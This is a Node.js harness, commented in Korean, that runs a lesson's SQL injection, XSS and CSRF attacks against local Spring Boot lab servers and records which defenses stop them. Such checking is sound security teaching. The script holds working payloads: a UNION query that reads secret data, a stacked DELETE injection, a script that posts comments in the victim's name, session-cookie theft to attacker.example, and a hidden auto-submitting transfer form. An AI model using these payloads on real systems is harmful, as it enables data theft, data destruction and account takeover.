// "웹 공격 세 가지" 실습의 여덟 가지 조합(SQL Injection 2, XSS 3, CSRF 3)을 실제 프로그램으로 실행한다.
//  - 서버: 스프링 부트 4.1.1 + 스프링 시큐리티 7.1.1 + Thymeleaf 3.1.5 (verify/spring/src/WebattackServer.java). 구성마다 자바 프로세스를 하나씩 띄운다.
//          화면의 코드는 실습 파일(src/lessons/37_webattack.js)의 code()에서 뽑아 WebattackScreen.java와 Thymeleaf 템플릿으로 만든다.
//          화면의 application.properties 줄(server.servlet.session.cookie.*)은 그대로 실행 인자로 준다.
//  - DB: 공용 MySQL 8.4(lab-mysql, 127.0.0.1:3307)의 lab_webattack 데이터베이스만 쓴다. MySQL Connector/J 9.7.0.
//  - 브라우저: 이 PC의 Chrome(--headless=new)을 조합마다 새 사용자 데이터 폴더로 띄워 DevTools 프로토콜로 조종한다.
//          --host-resolver-rules로 화면의 이름을 이 PC의 시험 서버로 보낸다(그 밖의 이름은 찾지 못하게 막는다).
//            bank.example:443 → 127.0.0.1:20420 (CSRF의 은행 서버, https)
//            shop.example:443 → 127.0.0.1:20421 (SQL Injection과 XSS의 서버, https)
//            attacker.example:443, blog.bank.example:443 → 127.0.0.1:20430 (공격자 페이지와 같은 사이트의 다른 서브도메인 페이지를 내주는 Node 서버)
//          인증서는 이 실행이 만든 자체 서명 인증서이고 Chrome에는 --ignore-certificate-errors-spki-list로 그것만 믿게 한다.
//  - 공격은 이 실행이 띄운 시험 서버에만 보낸다.
// 사용: node verify/spring/webattack_run.js      결과: verify/spring/webattack_run.out.txt
const fs = require('fs'), path = require('path'), cp = require('child_process'), https = require('https'), crypto = require('crypto');
const { load } = require('../model_rows.js');
const L = load('webattack');
const JDK = 'E:/dev/jdk-21.0.12.1+1/bin', LIB = 'E:/dev/java-interview-lab/verify/spring', CP = LIB + '/libs/*;' + LIB + '/libs-webattack/*';
const CHROME = 'C:/Program Files/Google/Chrome/Application/chrome.exe', DBG = 20440;
const root = path.join(__dirname, '..', '..'), OUT = path.join(root, 'verify', 'out', 'webattack'), SRC = path.join(__dirname, 'src');
const MYSQL = 'jdbc:mysql://127.0.0.1:3307/lab_webattack?allowPublicKeyRetrieval=true&useSSL=false', MYSQL_PASS = 'labtest';
const sleep = ms => new Promise(r => setTimeout(r, ms));
fs.mkdirSync(OUT, { recursive: true });

// ---------- 화면의 코드에서 서버 코드와 템플릿 만들기 ----------
const code = c => L.code(Object.assign({ atk: 'sqli', d1: 'none', d2: 'none', d3: 'none' }, c));
const ind = (t, n) => t.split('\n').map(x => (x ? ' '.repeat(n) + x : x)).join('\n');
const props = t => t.split('\n').filter(l => /^server\.[\w.-]+=\S+$/.test(l)).map(l => '--' + l);
const tokenAll = code({ atk: 'csrf', d3: 'token' }), cut = tokenAll.indexOf('\n\n<!--');
const tokenJava = tokenAll.slice(0, cut), tokenHtml = tokenAll.slice(cut + 2).split('\n\n#')[0];
if (!/^\/\/[^\n]*\n@Bean\nSecurityFilterChain filterChain\(HttpSecurity http\) throws Exception \{[\s\S]*return http\.build\(\);\n\}$/.test(tokenJava)) throw new Error('화면의 filterChain 모양이 달라졌다');
const noneAll = code({ atk: 'csrf', d3: 'none' }), ctrl = noneAll.split('\n\n')[0];
const disableExpr = /http\.csrf\(csrf -> csrf\.disable\(\)\)/.exec(noneAll)[0];
if (!/\/\/ CSRF 보호를 끈 상태: http\.csrf\(csrf -> csrf\.disable\(\)\)/.test(code({ atk: 'csrf', d3: 'samesite' }))) throw new Error('SameSite 화면의 csrf.disable 줄이 없다');
const ctrlRun = ctrl.replace('    // 세션 쿠키로 로그인 사용자를 확인하고 이체한다\n', '    // 세션 쿠키로 로그인 사용자를 확인하고 이체한다\n    WebattackServer.transfer(to, amount);   // 시험용 기록 (화면에 없는 줄)\n');
if (ctrlRun === ctrl) throw new Error('화면의 이체 메서드 모양이 달라졌다');
const disableJava = tokenJava.split('\n').filter(l => !/^    \/\/ (csrf\(|POST 같은)/.test(l)).join('\n').replace('    return http.build();', '    ' + disableExpr + ';   // 화면의 "CSRF 검증 없음"과 "CSRF 보호를 끈 상태" 줄\n    return http.build();');
const javaSrc = [
  'import java.sql.Connection;', 'import java.sql.PreparedStatement;', 'import java.sql.ResultSet;', 'import java.sql.Statement;',
  'import org.springframework.boot.autoconfigure.condition.ConditionalOnProperty;', 'import org.springframework.context.annotation.Bean;', 'import org.springframework.security.config.Customizer;',
  'import org.springframework.security.config.annotation.web.builders.HttpSecurity;', 'import org.springframework.security.web.SecurityFilterChain;',
  'import org.springframework.web.bind.annotation.GetMapping;', 'import org.springframework.web.bind.annotation.PostMapping;', 'import org.springframework.web.bind.annotation.RequestParam;', 'import org.springframework.web.bind.annotation.RestController;', '',
  '// webattack_run.js가 실습 파일(src/lessons/37_webattack.js)의 code()에서 만든 파일이다. 손으로 고치지 않는다.',
  '// 화면에 생략된 것(클래스·메서드 선언, import, 매개변수)만 붙였고, 메서드 안의 줄은 화면 그대로다.',
  'class WebattackScreen {',
  '    // 화면: SQL Injection · 방어 없음', '    static ResultSet concat(Statement statement, String email, String password) throws Exception {', ind(code({ atk: 'sqli', d1: 'none' }), 8), '        return rs;', '    }', '',
  '    // 화면: SQL Injection · 파라미터 바인딩', '    static ResultSet bind(Connection connection, String email, String password) throws Exception {', ind(code({ atk: 'sqli', d1: 'bind' }), 8), '        return rs;', '    }', '',
  '    // 화면: CSRF · CSRF 토큰', '    static class TokenChain {', ind(tokenJava, 8), '    }', '',
  '    // 화면: CSRF · 방어 없음, SameSite=Lax만 (화면의 filterChain에 화면의 csrf.disable()을 더한 것)', '    static class DisableChain {', ind(disableJava, 8), '    }', '',
  '    // 화면: CSRF의 이체 컨트롤러', '    @RestController @ConditionalOnProperty(name = "lab.csrf", havingValue = "true")', '    static class TransferController {', ind(ctrlRun, 8), '    }', '',
  '    // 시험용: 지금 세션이 누구로 로그인돼 있는지 (화면에 없음)', '    @RestController @ConditionalOnProperty(name = "lab.csrf", havingValue = "true")', '    static class MeController {',
  '        @GetMapping(value = "/me", produces = "text/plain;charset=UTF-8")', '        String me() { return WebattackServer.user(); }', '    }', '}', ''].join('\n');
fs.writeFileSync(path.join(SRC, 'WebattackScreen.java'), javaSrc);
const tpl = (title, body) => '<!DOCTYPE html>\n<html xmlns:th="http://www.thymeleaf.org">\n<head><meta charset="UTF-8"><title>' + title + '</title></head>\n<body>\n' + body + '\n</body>\n</html>\n';
for (const d2 of ['none', 'escape', 'httponly']) {
  const dir = path.join(OUT, 'templates-' + d2); fs.mkdirSync(dir, { recursive: true });
  const line = code({ atk: 'xss', d2 }).split('\n\n#')[0];
  fs.writeFileSync(path.join(dir, 'post.html'), tpl('게시글', '<h1>게시글</h1>\n<div class="comment" th:each="comment : ${comments}">\n' + line + '\n</div>\n<form method="post" th:action="@{/comments}"><textarea name="content"></textarea><button>등록</button></form>'));
}
{ const dir = path.join(OUT, 'templates-token'); fs.mkdirSync(dir, { recursive: true });
  const form = tokenHtml.replace('\n</form>', '\n    <input name="to" value="친구 계좌"><input name="amount" value="1000"><button>이체</button>\n</form>');
  if (form === tokenHtml) throw new Error('이체 화면의 폼 모양이 달라졌다');
  fs.writeFileSync(path.join(dir, 'transfer-form.html'), tpl('이체', form)); }

// ---------- 인증서, 컴파일, DB ----------
const keyFile = path.join(OUT, 'key.pem'), certFile = path.join(OUT, 'cert.pem');
cp.execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', keyFile, '-out', certFile, '-days', '3', '-subj', '/CN=lab webattack test', '-addext', 'subjectAltName=DNS:bank.example,DNS:blog.bank.example,DNS:shop.example,DNS:attacker.example'], { stdio: 'ignore', env: Object.assign({}, process.env, { MSYS_NO_PATHCONV: '1' }) });
const CERT = fs.readFileSync(certFile), KEY = fs.readFileSync(keyFile);
const SPKI = crypto.createHash('sha256').update(new crypto.X509Certificate(CERT).publicKey.export({ type: 'spki', format: 'der' })).digest('base64');
const classes = path.join(OUT, 'classes');
cp.execFileSync(JDK + '/javac', ['-encoding', 'UTF-8', '-parameters', '-proc:none', '-cp', CP, '-d', classes, path.join(SRC, 'WebattackServer.java'), path.join(SRC, 'WebattackScreen.java')], { stdio: 'inherit' });
function sql(text) { return cp.execFileSync('docker', ['exec', '-i', 'lab-mysql', 'mysql', '-uroot', '-p' + MYSQL_PASS, '--default-character-set=utf8mb4', '-N'], { input: text, encoding: 'utf8', stdio: ['pipe', 'pipe', 'ignore'] }); }
function seed() {
  sql(`create database if not exists lab_webattack character set utf8mb4;
use lab_webattack;
drop table if exists member; create table member(id int primary key, email varchar(100), password varchar(100), name varchar(50));
insert into member values (1, 'admin@shop.example', 'admin-test-pass', '관리자'), (2, 'kim@shop.example', 'kim-test-pass', '김민수');
drop table if exists secret_memo; create table secret_memo(id int primary key, owner varchar(50), memo varchar(200));
insert into secret_memo values (1, 'admin', '관리자만 보는 메모');
drop table if exists comment; create table comment(id int auto_increment primary key, author varchar(50), content text);`);
}

// ---------- 서버 띄우기 ----------
async function server(variant, port, extra, tdir) {
  const log = path.join(OUT, 'server-' + variant + '-' + port + '-' + Date.now() + '.log');
  const plain = (extra || []).includes('--lab.plain-http=true');   // 덧붙인 확인 하나만 https 없이 띄운다
  const args = ['-Dfile.encoding=UTF-8', '-Dstdout.encoding=UTF-8', '-cp', CP + ';' + classes, 'WebattackServer', '--server.port=' + port, '--server.address=127.0.0.1'].concat(plain ? [] : [
    '--server.ssl.certificate=file:' + certFile.replace(/\\/g, '/'), '--server.ssl.certificate-private-key=file:' + keyFile.replace(/\\/g, '/')], [
    '--lab.log=' + log, '--lab.variant=' + variant, '--lab.mysql=' + MYSQL, '--lab.mysql-pass=' + MYSQL_PASS, '--logging.level.root=WARN', '--spring.thymeleaf.cache=false'])
    .concat(tdir ? ['--spring.thymeleaf.prefix=file:' + path.join(OUT, tdir).replace(/\\/g, '/') + '/'] : [], extra || []);
  const out = fs.openSync(log + '.stdout', 'w');
  const proc = cp.spawn(JDK + '/java', args, { stdio: ['ignore', out, out] });
  for (let i = 0; i < 600; i++) { if (fs.existsSync(log) && fs.readFileSync(log, 'utf8').includes('READY|')) break; if (proc.exitCode !== null) break; await sleep(200); }
  if (!fs.existsSync(log)) throw new Error('서버가 뜨지 않음: ' + variant + '\n' + fs.readFileSync(log + '.stdout', 'utf8').slice(-3000));
  return { lines: () => fs.readFileSync(log, 'utf8').split('\n').filter(Boolean), stop: async () => { proc.kill(); await new Promise(r => proc.exitCode !== null ? r() : proc.on('exit', r)); fs.closeSync(out); }, args: extra || [] };
}
// 시험 서버에 직접 보내는 HTTPS 요청 (공격자가 브라우저 없이 보내는 요청, 공격자의 댓글 작성)
function req(port, host, method, p, o) {
  o = o || {};
  return new Promise((res, rej) => {
    const body = o.form ? new URLSearchParams(o.form).toString() : null, headers = { Host: host };
    if (o.cookie) headers.Cookie = o.cookie;
    if (body) { headers['Content-Type'] = 'application/x-www-form-urlencoded'; headers['Content-Length'] = Buffer.byteLength(body); }
    const r = https.request({ host: '127.0.0.1', port, servername: host, ca: CERT, method, path: p, headers }, x => { let b = ''; x.setEncoding('utf8'); x.on('data', d => b += d); x.on('end', () => res({ status: x.statusCode, headers: x.headers, body: b })); });
    r.on('error', rej); if (body) r.write(body); r.end();
  });
}
const sidOf = h => { const c = [].concat(h['set-cookie'] || []).find(x => x.startsWith('JSESSIONID=')); return c ? c.split(';')[0] : null; };
const csrfOf = b => (/name="_csrf"[^>]*value="([^"]+)"/.exec(b) || /value="([^"]+)"[^>]*name="_csrf"/.exec(b) || [])[1];
async function loginHttp(port, host, user, pw) {
  const page = await req(port, host, 'GET', '/login');
  let cookie = sidOf(page.headers); const t = csrfOf(page.body);
  const r = await req(port, host, 'POST', '/login', { cookie, form: Object.assign({ username: user, password: pw }, t ? { _csrf: t } : {}) });
  return sidOf(r.headers) || cookie;
}

// ---------- 공격자 쪽 Node 서버 (attacker.example, blog.bank.example) ----------
const csrfBox = L.simulate({ atk: 'csrf', d1: 'none', d2: 'none', d3: 'none' }).events[1].snap.box[1];
if (csrfBox[0] !== '공격자 사이트에 숨겨진 폼') throw new Error('화면의 공격자 폼을 찾지 못함');
const atkLog = [];
const attacker = https.createServer({ key: KEY, cert: CERT }, (q, s) => {
  const host = (q.headers.host || '').split(':')[0], u = new URL(q.url, 'https://' + host);
  atkLog.push({ host, path: u.pathname, v: u.searchParams.get('v'), me: u.searchParams.get('me'), cookie: q.headers.cookie || '', at: Date.now() });
  if (u.pathname === '/csrf') { s.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return s.end('<!doctype html><meta charset="utf-8"><title>event</title>\n' + csrfBox[1]); }
  if (u.pathname === '/lax-link') { s.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); return s.end('<!doctype html><meta charset="utf-8"><title>link</title><a href="https://bank.example/me">bank</a>'); }
  s.writeHead(200, { 'Content-Type': 'text/plain' }); s.end('ok');
});

// ---------- Chrome ----------
const RULES = 'MAP bank.example:443 127.0.0.1:20420, MAP shop.example:443 127.0.0.1:20421, MAP attacker.example:443 127.0.0.1:20430, MAP blog.bank.example:443 127.0.0.1:20430, MAP bank.example:80 127.0.0.1:20422, MAP * ~NOTFOUND, EXCLUDE 127.0.0.1';
const used = []; let chromeVersion = '';
async function launch(name) {
  const dir = path.join(OUT, 'chrome-' + name); fs.rmSync(dir, { recursive: true, force: true }); fs.mkdirSync(dir, { recursive: true }); used.push(dir);
  const proc = cp.spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-first-run', '--no-default-browser-check', '--remote-debugging-port=' + DBG, '--user-data-dir=' + dir,
    '--host-resolver-rules=' + RULES, '--ignore-certificate-errors-spki-list=' + SPKI, 'about:blank'], { stdio: 'ignore' });
  const exited = new Promise(r => proc.on('exit', r));
  let info;
  for (let i = 0; i < 100 && !info; i++) { try { info = await (await fetch('http://127.0.0.1:' + DBG + '/json/version')).json(); } catch (e) { await sleep(100); } }
  if (!info) throw new Error('Chrome이 뜨지 않음'); chromeVersion = info.Browser;
  const ws = new WebSocket(info.webSocketDebuggerUrl); await new Promise((r, j) => { ws.onopen = r; ws.onerror = j; });
  let id = 0; const wait = {}, events = [];
  ws.onmessage = m => { const o = JSON.parse(m.data); if (o.id && wait[o.id]) { wait[o.id](o); delete wait[o.id]; } else if (o.method) events.forEach(f => f(o)); };
  const send = (method, params, sessionId) => new Promise((r, j) => { const n = ++id, t = setTimeout(() => j(new Error('응답 없음: ' + method)), 30000); wait[n] = o => { clearTimeout(t); o.error ? j(new Error(method + ': ' + o.error.message)) : r(o.result); }; ws.send(JSON.stringify({ id: n, method, params: params || {}, sessionId })); });
  const { targetId } = await send('Target.createTarget', { url: 'about:blank' });
  const { sessionId } = await send('Target.attachToTarget', { targetId, flatten: true });
  await send('Page.enable', {}, sessionId);
  const loadOnce = () => new Promise((r, j) => { const t = setTimeout(() => j(new Error('페이지가 열리지 않음')), 20000), f = o => { if (o.method === 'Page.loadEventFired' && o.sessionId === sessionId) { clearTimeout(t); events.splice(events.indexOf(f), 1); r(); } }; events.push(f); });
  const evaluate = async expr => { const r = await send('Runtime.evaluate', { expression: expr, awaitPromise: true, returnByValue: true }, sessionId); if (r.exceptionDetails) throw new Error('스크립트 오류: ' + JSON.stringify(r.exceptionDetails).slice(0, 300)); return r.result.value; };
  // 주소로 가기, 또는 페이지 안에서 이동을 일으키는 스크립트를 실행하고 다음 페이지가 다 열릴 때까지 기다리기 (자동 제출처럼 두 번 이동하면 n=2)
  const go = async url => { const l = loadOnce(); await send('Page.navigate', { url }, sessionId); await l; };
  const act = async (expr, n) => { for (let i = 0; i < (n || 1); i++) { const l = loadOnce(); if (i === 0) await evaluate(expr); await l; } };
  // 주소로 가서, 그 페이지가 스스로 다른 사이트로 넘어가(자동 제출) 그쪽 페이지가 다 열릴 때까지 기다린다
  const goAndFollow = async url => { const first = new URL(url).host; await send('Page.navigate', { url }, sessionId); for (let i = 0; i < 200; i++) { await sleep(100); try { const st = await evaluate('location.host + " " + document.readyState'); if (!st.startsWith(first + ' ') && st.endsWith(' complete')) return; } catch (e) {} } throw new Error('자동 제출 뒤 페이지가 열리지 않음: ' + url); };
  const cookies = async () => (await send('Storage.getCookies', {})).cookies;
  const close = async () => { try { await send('Browser.close'); } catch (e) {} await Promise.race([exited, sleep(15000)]); };
  return { go, act, goAndFollow, evaluate, cookies, close };
}
async function loginChrome(b, host) {
  await b.go('https://' + host + '/login');
  await b.act("document.querySelector('input[name=username]').value = 'kim'; document.querySelector('input[name=password]').value = 'victim-pass'; document.querySelector('form').submit(); 1");
  return b.evaluate('location.pathname');
}
const cookieDesc = c => c ? 'JSESSIONID;' + ['httpOnly=' + c.httpOnly, 'secure=' + c.secure, 'sameSite=' + (c.sameSite || '(지정 안 함)')].join(';') : '(없음)';

const lines = [];
const put = (k, o) => { const l = k + ' => ' + Object.entries(o).map(([a, b]) => a + '=' + String(b).replace(/\r?\n/g, '\\n').replace(/\|/g, '¦')).join('|'); lines.push(l); console.error(l); };

(async () => {
  try {
    cp.execFileSync('powershell', ['-NoProfile', '-Command', "Get-CimInstance Win32_Process -Filter \"Name='chrome.exe'\" | Where-Object { $_.CommandLine -like '*remote-debugging-port=" + DBG + "*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }"], { stdio: 'ignore' });
    await new Promise(r => attacker.listen(20430, '127.0.0.1', r));
    seed();
    let ready = '';

    // ===== SQL Injection =====
    {
      const box = L.simulate({ atk: 'sqli', d1: 'none', d2: 'none', d3: 'none' }).events[0].snap.box[0][1];
      const email = /이메일: (.*)/.exec(box)[1], pw = /비밀번호: (.*)/.exec(box)[1];
      const S = await server('sqli', 20421, []);
      ready = S.lines()[0];
      const login = async (way, opt, e, p) => (await req(20421, 'shop.example', 'POST', '/member/login', { form: { way, opt, email: e, password: p } })).body;
      const count = async () => (await req(20421, 'shop.example', 'GET', '/member/count')).body;
      const parse = t => { const f = {}; t.split('|').forEach((x, i) => { if (i === 0) f.result = x; else { const k = x.indexOf('='); f[x.slice(0, k)] = x.slice(k + 1); } }); return f; };
      put('sqli|none', Object.assign({ email, password: pw }, parse(await login('concat', 'default', email, pw))));
      put('sqli|bind', Object.assign({ email, password: pw }, parse(await login('bind', 'default', email, pw))));
      put('x|sqli|bind-server-prepared', parse(await login('bind', 'server', email, pw)));
      put('x|sqli|right-password-bind', parse(await login('bind', 'default', 'admin@shop.example', 'admin-test-pass')));
      const union = "' UNION SELECT 1, owner, 'x', memo FROM secret_memo -- ";
      put('x|sqli|union-concat', Object.assign({ password: union }, parse(await login('concat', 'default', email, union))));
      put('x|sqli|union-bind', Object.assign({ password: union }, parse(await login('bind', 'default', email, union))));
      const multi = "'; DELETE FROM member; -- ";
      const c0 = await count(), m1 = parse(await login('concat', 'default', email, multi)), c1 = await count();
      put('x|sqli|multi-default', Object.assign({ password: multi, before: c0, after: c1 }, m1));
      const m2 = parse(await login('concat', 'multi', email, multi)), c2 = await count();
      put('x|sqli|multi-allowMultiQueries', Object.assign({ password: multi, before: c1, after: c2 }, m2));
      await S.stop(); seed();
    }

    // ===== XSS =====
    const xssBox = L.simulate({ atk: 'xss', d1: 'none', d2: 'none', d3: 'none' }).events[0].snap.box[0];
    if (xssBox[0] !== '공격자가 남긴 댓글') throw new Error('화면의 댓글을 찾지 못함');
    // 화면에 없는 덧붙인 확인: 같은 페이지의 _csrf 값을 읽어 피해자 이름으로 댓글을 쓰는 스크립트 (HttpOnly여도 피해자 권한으로 요청할 수 있는가)
    const actAs = "<script>\n  addEventListener('DOMContentLoaded', () => fetch('/comments', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'content=' + encodeURIComponent('피해자가 쓰지 않은 글') + '&_csrf=' + document.querySelector('input[name=_csrf]').value }))\n</script>";
    for (const d2 of ['none', 'escape', 'httponly', 'default']) {
      seed();
      const extra = d2 === 'default' ? [] : props(code({ atk: 'xss', d2 }));
      const S = await server('xss', 20421, extra, 'templates-' + (d2 === 'default' ? 'none' : d2));
      const lee = await loginHttp(20421, 'shop.example', 'lee', 'attacker-pass');
      const form = await req(20421, 'shop.example', 'GET', '/post', { cookie: lee });
      const posted = await req(20421, 'shop.example', 'POST', '/comments', { cookie: lee, form: { content: xssBox[1], _csrf: csrfOf(form.body) } });
      const stored = sql("select author, content = '" + xssBox[1].replace(/'/g, "''").replace(/\n/g, '\\n') + "' from lab_webattack.comment").trim();
      const html = (await req(20421, 'shop.example', 'GET', '/post', { cookie: lee })).body;
      const commentHtml = /<div class="comment">\s*([\s\S]*?)\s*<\/div>/.exec(html)[1].replace(/<!--[\s\S]*?-->\s*/g, '');
      const b = await launch('xss-' + d2);
      atkLog.length = 0;
      await loginChrome(b, 'shop.example');
      const victim = (await b.cookies()).find(c => c.name === 'JSESSIONID' && c.domain === 'shop.example');
      await b.go('https://shop.example/post');
      await sleep(1500);
      const dom = await b.evaluate("JSON.stringify({ scripts: document.querySelectorAll('.comment script').length, text: document.querySelector('.comment p').textContent, js: document.cookie })");
      const hits = atkLog.filter(x => x.host === 'attacker.example' && x.path === '/c'), v = hits.length ? hits[0].v : null;
      const stolen = v && /JSESSIONID=([^;\s]+)/.exec(v), sameAsVictim = !!(stolen && victim && stolen[1] === victim.value);
      const takeover = stolen ? (await req(20421, 'shop.example', 'GET', '/me', { cookie: 'JSESSIONID=' + stolen[1] })).body : '-';
      // 덧붙인 확인: 피해자 권한으로 요청
      const form2 = await req(20421, 'shop.example', 'GET', '/post', { cookie: lee });
      await req(20421, 'shop.example', 'POST', '/comments', { cookie: lee, form: { content: actAs, _csrf: csrfOf(form2.body) } });
      await b.go('https://shop.example/post'); await sleep(1500);
      const byVictim = sql("select count(*) from lab_webattack.comment where author = 'kim'").trim();
      await b.close();
      put('xss|' + d2, { args: extra.join(' ') || '(쿠키 설정 없음)', setCookie: cookieDesc(victim), commentPost: posted.status + ' ' + (posted.headers.location || '').replace(/https:\/\/[^/]+/, ''), stored: stored.replace(/\t/, ' sameAsScreen='), html: commentHtml,
        scriptElements: JSON.parse(dom).scripts, shownText: JSON.parse(dom).text, documentCookie: JSON.parse(dom).js.replace(/JSESSIONID=[^;]+/, 'JSESSIONID=(값)') || '(빈 글)',
        attackerGot: hits.length ? 'v=' + (v ? v.replace(/JSESSIONID=[^;]+/, 'JSESSIONID=(값)') : '') : '(요청 없음)', stolenIsVictimSession: sameAsVictim, takeoverMe: takeover, extraActAsVictimComments: byVictim });
      await S.stop();
    }

    // ===== CSRF =====
    const csrfCases = [
      ['none', 'csrf-disable', props(code({ atk: 'csrf', d3: 'none' }))],
      ['token', 'csrf-token', props(code({ atk: 'csrf', d3: 'token' }))],
      ['samesite', 'csrf-disable', props(code({ atk: 'csrf', d3: 'samesite' }))],
      ['x-nosamesite', 'csrf-disable', []],                                                                       // 덧붙인 확인: SameSite를 지정하지 않은 쿠키 (스프링 부트 기본)
      ['x-none-without-secure', 'csrf-disable', ['--server.servlet.session.cookie.same-site=none', '--lab.plain-http=true']],   // 덧붙인 확인: SameSite=None인데 Secure가 없으면 (Tomcat은 https 요청의 세션 쿠키에 Secure를 스스로 붙이므로 http로 띄운다)
    ];
    for (const [k, variant, extra] of csrfCases) {
      const plainHttp = extra.includes('--lab.plain-http=true'), bankPort = plainHttp ? 20422 : 20420, bankUrl = plainHttp ? 'http://bank.example' : 'https://bank.example';
      const S = await server(variant, bankPort, extra.concat(['--lab.csrf=true']), variant === 'csrf-token' ? 'templates-token' : null);
      const b = await launch('csrf-' + k);
      const at = Date.now();
      const after = plainHttp ? (await b.go(bankUrl + '/login'), await b.act("document.querySelector('input[name=username]').value = 'kim'; document.querySelector('input[name=password]').value = 'victim-pass'; document.querySelector('form').submit(); 1"), await b.evaluate('location.pathname')) : await loginChrome(b, 'bank.example');
      const victim = (await b.cookies()).find(c => c.name === 'JSESSIONID' && c.domain === 'bank.example');
      const o = { setCookie: cookieDesc(victim), afterLogin: after, args: extra.join(' ') || '(쿠키 설정 없음)' };
      const n0 = S.lines().length;
      const attack = async () => {
        const from = S.lines().length;
        await b.goAndFollow('https://attacker.example/csrf');
        await sleep(300);
        const got = S.lines().slice(from), post = got.find(l => l.startsWith('REQ|POST|/transfer|'));
        const f = {}; if (post) post.split('|').slice(3).forEach(x => { const i = x.indexOf('='); f[x.slice(0, i)] = x.slice(i + 1); });
        return { post: post ? 'cookie=' + (f.cookie === '-' ? '없음' : victim && f.cookie === victim.value ? '피해자의 세션 쿠키' : '다른 값') + ',_csrf=' + f._csrf + ',status=' + f.status + (f.location !== '-' ? ',location=' + f.location.replace(/;jsessionid=[^/?]*/, ';jsessionid=(값)') : '') : '(도착 안 함)',
          transfer: got.filter(l => l.startsWith('TRANSFER|')).join(',') || '(실행 안 됨)', landed: await b.evaluate('location.href') };
      };
      if (k === 'x-none-without-secure') {
        o.loginPost = (S.lines().find(l => l.startsWith('REQ|POST|/login|')) || '-').split('|').slice(3).join(',').replace(/cookie=[^,]+/, 'cookie=(값)');
        o.cookiesStored = (await b.cookies()).filter(c => c.domain === 'bank.example').map(c => c.name).join(',') || '(없음)';
        await b.go(bankUrl + '/me'); o.meInBrowser = await b.evaluate('location.pathname + " " + document.body.innerText.slice(0, 20)');
      } else if (k === 'x-nosamesite') {
        Object.assign(o, Object.fromEntries(Object.entries(await attack()).map(([a, v]) => ['soon_' + a, v])));
        o.soon_secondsAfterLogin = Math.round((Date.now() - at) / 1000);
        while (Date.now() - at < 130000) await sleep(1000);
        Object.assign(o, Object.fromEntries(Object.entries(await attack()).map(([a, v]) => ['later_' + a, v])));
        o.later_secondsAfterLogin = Math.round((Date.now() - at) / 1000);
      } else {
        if (k === 'token') {
          await b.go('https://bank.example/transfer-form');
          o.ownFormHiddenCsrf = await b.evaluate("(() => { const i = document.querySelector('form input[type=hidden][name=_csrf]'); return i ? '있음(값 ' + i.value.length + '자)' : '없음'; })()");
          const from = S.lines().length;
          await b.act("document.querySelector('form').submit(); 1");
          const got = S.lines().slice(from);
          o.ownFormPost = (got.find(l => l.startsWith('REQ|POST|/transfer|')) || '').split('|').slice(3).join(',').replace(/cookie=[^,]+/, 'cookie=(세션)');
          o.ownFormTransfer = got.filter(l => l.startsWith('TRANSFER|')).join(',') || '(실행 안 됨)';
        }
        if (k === 'samesite') {
          // 덧붙인 확인(공격 전에, 로그인한 그대로): 다른 사이트에서 링크로 넘어가는 GET에는 Lax 쿠키가 붙는가, 같은 사이트의 다른 서브도메인에서 보낸 POST에는 붙는가
          await b.go('https://attacker.example/lax-link');
          await b.act("document.querySelector('a').click(); 1");
          o.laxLinkGetMe = await b.evaluate('location.pathname + " " + document.body.innerText.trim()');
          const from = S.lines().length;
          await b.goAndFollow('https://blog.bank.example/csrf'); await sleep(300);
          const got = S.lines().slice(from), post = got.find(l => l.startsWith('REQ|POST|/transfer|')) || '';
          o.subdomainPost = post.includes('cookie=' + (victim ? victim.value : '?')) ? '피해자의 세션 쿠키가 붙음' : post ? '쿠키 없음' : '(도착 안 함)';
          o.subdomainTransfer = got.filter(l => l.startsWith('TRANSFER|')).join(',') || '(실행 안 됨)';
        }
        Object.assign(o, await attack());
      }
      // 공격 뒤에도 브라우저의 세션 쿠키가 로그인할 때 받은 그대로인가 (쿠키 없이 온 요청에 서버가 새 세션 쿠키를 내려 줄 수 있다)
      { const now = (await b.cookies()).find(c => c.name === 'JSESSIONID' && c.domain === 'bank.example'); o.victimCookieAfter = !now ? '(없음)' : victim && now.value === victim.value ? '로그인할 때 받은 그대로' : '새 값으로 바뀜'; }
      await b.close();
      await S.stop();
      put('csrf|' + k, o);
    }
    lines.unshift('# ' + ready.replace('READY|', '').replace(/\|variant=.*/, '') + ' | thymeleaf 3.1.5.RELEASE | ' + chromeVersion + ' (--headless=new, 조합마다 새 사용자 데이터 폴더) | MySQL ' + sql('select version()').trim() + ' (lab-mysql), MySQL Connector/J 9.7.0 | node ' + process.version);
    fs.writeFileSync(path.join(__dirname, 'webattack_run.out.txt'), lines.join('\n') + '\n');
    console.log(lines.join('\n'));
  } finally {
    await new Promise(r => { attacker.close(r); attacker.closeAllConnections(); });
    await sleep(3000);
    used.forEach(d => { try { fs.rmSync(d, { recursive: true, force: true, maxRetries: 5, retryDelay: 1000 }); } catch (e) { console.error('지우지 못함: ' + d); } });
  }
})().catch(e => { console.error(e); process.exit(1); });
